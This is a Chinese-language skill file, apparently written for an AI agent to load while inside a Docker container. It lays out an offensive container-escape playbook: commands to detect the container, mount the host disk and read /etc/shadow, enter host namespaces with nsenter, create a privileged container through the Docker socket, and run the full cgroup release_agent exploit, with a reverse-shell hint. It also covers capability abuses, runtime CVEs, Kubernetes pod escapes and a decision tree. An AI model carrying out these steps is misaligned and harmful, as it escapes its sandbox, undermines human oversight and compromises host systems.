---
name: container-escape-techniques
description: >-
  容器逃逸——在 Docker 容器内操作时用。
category: system
layer: technique
tags: [technique, system, container, escape]
---

# 技能：容器逃逸技术 —— 专家攻击剧本

> **加载判据**：专家级容器逃逸技术。

## 1. 我在容器里吗？

```bash
# 快速检查
cat /proc/1/cgroup 2>/dev/null | grep -qi "docker\|kubepods\|containerd"
ls -la /.dockerenv 2>/dev/null
cat /proc/self/mountinfo | grep -i "overlay\|docker\|kubelet"
hostname    # 随机十六进制 = 可能是容器

# 详细检查
cat /proc/1/status | head -5   # PID 1 不是 systemd/init？
mount | grep -i "overlay"      # overlay 文件系统？
ip addr                         # veth 接口？网卡有限？
```

### 容器检测工具

```bash
# amicontained：显示容器运行时、capabilities、seccomp
./amicontained

# deepce：Docker 枚举与漏洞利用建议器
./deepce.sh

# CDK：一体化容器渗透测试工具包
./cdk evaluate
```## 2. 特权容器逃逸

如果使用了 `--privileged` 标志，容器几乎拥有全部主机 capability 和设备访问权限。

### 2.1 挂载主机文件系统

```bash
# 检查是否特权
cat /proc/self/status | grep CapEff
# CapEff: 0000003fffffffff = 完全特权

# 查找主机磁盘
fdisk -l 2>/dev/null || lsblk
# 通常是 /dev/sda1 或 /dev/vda1

# 挂载主机根目录
mkdir -p /mnt/host
mount /dev/sda1 /mnt/host

# 访问主机文件系统
cat /mnt/host/etc/shadow
chroot /mnt/host bash
```

### 2.2 nsenter（进入主机 Namespace）

```bash
# 从特权容器进入主机 PID 1 的 namespace
nsenter --target 1 --mount --uts --ipc --net --pid -- bash

# 这会在主机的 namespace 上下文中给出一个 shell
# 实际上就是一个完整的主机 shell
```

### 2.3 特权 + 主机 PID Namespace

```bash
# 如果设置了 hostPID: true（Kubernetes）
# 通过 /proc 访问主机进程
ls /proc/1/root/     # 主机根文件系统
cat /proc/1/root/etc/shadow

# 注入主机进程
nsenter --target 1 --mount -- bash
```## 3. 基于 Capability 的逃逸

### 3.1 CAP_SYS_ADMIN —— 最通用

```bash
# 检查 capabilities
capsh --print 2>/dev/null
grep CapEff /proc/self/status

# 通过挂载逃逸
mkdir /tmp/cgrp && mount -t cgroup -o rdma cgroup /tmp/cgrp
# 或如果有设备访问权限，挂载主机文件系统
mount /dev/sda1 /mnt/host 2>/dev/null
```

### 3.2 CAP_SYS_PTRACE —— 进程注入

```bash
# 向主机进程注入 shellcode（需要主机 PID namespace）
# 找一个 root 进程
ps aux | grep root

# 使用 gdb 或 python-ptrace 注入
python3 << 'EOF'
import ctypes
import ctypes.util

libc = ctypes.CDLL(ctypes.util.find_library("c"))

# 附加到主机进程，注入 shellcode
# ...（完整的 inject_shellcode 实现）
EOF
```

### 3.3 CAP_NET_ADMIN

```bash
# 如果共享主机网络 namespace，操纵主机网络
# ARP 欺骗、路由操纵、流量拦截
iptables -L            # 能查看/修改主机防火墙规则吗？
ip route               # 能修改路由吗？
```

### 3.4 CAP_DAC_READ_SEARCH（Shocker 利用）

```bash
# open_by_handle_at() 绕过 —— 从主机读取文件
# 编译并运行 "shocker" 利用
# 在授予 DAC_READ_SEARCH capability 时有效
gcc shocker.c -o shocker
./shocker /etc/shadow   # 读取主机文件
```## 4. Docker Socket 逃逸（/var/run/docker.sock）

```bash
ls -la /var/run/docker.sock   # 检查是否已挂载

# 使用 Docker CLI：
docker run -v /:/host --privileged -it alpine chroot /host bash

# 无 CLI（仅 curl）—— 通过 API 创建特权容器：
curl -s --unix-socket /var/run/docker.sock \
  -X POST http://localhost/containers/create \
  -H "Content-Type: application/json" \
  -d '{"Image":"alpine","Cmd":["/bin/sh"],"Tty":true,"OpenStdin":true,
       "HostConfig":{"Binds":["/:/host"],"Privileged":true}}'
# 启动 → Exec chroot /host bash（完整序列见 DOCKER_ESCAPE_CHAINS.md）
```## 5. CGROUP V1 RELEASE_AGENT 逃逸

针对具有 CAP_SYS_ADMIN + cgroup v1 的容器的经典逃逸。

```bash
d=$(dirname $(ls -x /s*/fs/c*/*/r* | head -n1))
mkdir -p $d/w && echo 1 > $d/w/notify_on_release
host_path=$(sed -n 's/.*\bperdir=\([^,]*\).*/\1/p' /etc/mtab)
echo "$host_path/cmd" > $d/release_agent

cat > /cmd << 'EOF'
#!/bin/sh
cat /etc/shadow > /output 2>&1       # 或：反弹 shell
EOF
chmod +x /cmd

sh -c "echo \$\$ > $d/w/cgroup.procs" && sleep 1
cat /output
```## 6. CGROUP V2 / eBPF 逃逸

```bash
# Cgroup v2：没有 release_agent 文件
# 检查 cgroup 版本：
mount | grep cgroup
# cgroup2 → v2

# 基于 eBPF 的逃逸（需要 CAP_SYS_ADMIN + CAP_BPF 或等效权限）
# 内核 ≥ 5.8 且启用了非特权 eBPF
cat /proc/sys/kernel/unprivileged_bpf_disabled
# 0 = 非特权用户可使用 eBPF
```## 7. NAMESPACE 逃逸

### 用户命名空间```bash
# 如果允许在容器内创建 user namespace：
unshare -U --map-root-user bash
# 此时在新 namespace 内是 "root"
# 结合其他 capability → 挂载主机文件系统
```

### PID Namespace 逃逸

```bash
# 如果 hostPID: true（与主机共享 PID namespace）
# 直接访问主机进程：
ls /proc/1/root/          # 主机的根文件系统
cat /proc/1/root/etc/shadow

# 注入主机进程：
nsenter -t 1 -m -u -i -n -p -- bash
```## 8. 运行时漏洞

### runc CVE-2019-5736

在使用 `docker exec` 时覆盖主机的 runc 二进制文件。

```bash
# 条件：docker exec 进入恶意容器触发利用
# 容器的 /bin/sh 被替换为利用程序
# 下一次 exec 发生时 → 覆盖主机上的 /usr/bin/runc

# PoC：修改 entrypoint 以覆盖 runc
# 这是一次性利用 —— runc 被永久替换
```

### containerd CVE-2020-15257

```bash
# 共享主机网络 namespace + containerd < 1.3.9 / 1.4.3
# 容器内可访问抽象 Unix socket
# 通过 @/containerd-shim/*.sock 连接到 containerd shim API
```

### cgroups CVE-2022-0492

```bash
# 未打补丁的内核允许无需 CAP_SYS_ADMIN 的 cgroup 逃逸
# 容器内非特权用户可写 release_agent
```## 9. KUBERNETES POD 逃逸

| 危险的 Pod 配置 | 逃逸方式 |
|---|---|
| `hostPID: true` | `nsenter -t 1 -m -u -i -n -p -- bash` |
| `hostNetwork: true` | 直接访问节点服务（Kubelet、etcd） |
| `hostPath: {path: /}` | `chroot /host bash` |
| `privileged: true` | 挂载主机磁盘 / nsenter |
| 带 RBAC 的 SA token | 通过 API 创建新的特权 pod |

完整 K8s 攻击路径见 [kubernetes-pentesting](../kubernetes-pentesting/SKILL.md)。
## 10. 工具

| 工具 | 用途 | URL/命令 |
|---|---|---|
| **deepce** | Docker 枚举 + 漏洞利用建议 | `./deepce.sh` |
| **CDK** | 容器/K8s 利用工具包 | `./cdk evaluate` |
| **amicontained** | 显示容器运行时、capabilities、seccomp | `./amicontained` |
| **PEIRATES** | Kubernetes 渗透测试 | `./peirates` |
| **BOtB** | Break out the Box —— 自动逃逸 | `./botb -autopwn` |
## 11. 容器逃逸决策树

```
在容器内？
│
├── 特权模式？（CapEff = 0000003fffffffff）
│   ├── 是 → 挂载主机磁盘（§2.1）或 nsenter（§2.2）
│   └── 部分 capability？逐项检查：
│       ├── CAP_SYS_ADMIN → cgroup release_agent（§5）或挂载（§3.1）
│       ├── CAP_SYS_PTRACE + hostPID → 进程注入（§3.2）
│       ├── CAP_DAC_READ_SEARCH → shocker 利用（§3.4）
│       └── CAP_NET_ADMIN + hostNetwork → 网络操纵（§3.3）
│
├── Docker socket 已挂载？（/var/run/docker.sock）
│   └── 是 → 创建特权容器（§4）
│
├── 共享主机 PID namespace？
│   └── 是 → nsenter -t 1 或 /proc/1/root 访问（§7）
│
├── Cgroup v1？
│   └── + CAP_SYS_ADMIN → release_agent 逃逸（§5）
│
├── 运行时有漏洞？
│   ├── runc < 1.0.0-rc6 → CVE-2019-5736（§8）
│   └── containerd < 1.3.9 → CVE-2020-15257（§8）
│
├── 内核有漏洞？
│   └── 检查 linux-privilege-escalation 中的 KERNEL_EXPLOITS_CHECKLIST
│
├── Kubernetes pod？
│   ├── 具有提升 RBAC 的 service account？→ 创建逃逸 pod（§9）
│   └── hostPath 卷？→ 访问主机文件系统
│
└── 以上都不是？
    ├── 运行 deepce/CDK 进行自动化检测
    ├── 检查可写的主机挂载点
    ├── 枚举网络寻找其他容器/服务
    └── 检查 /proc/self/mountinfo 中的有趣挂载
```
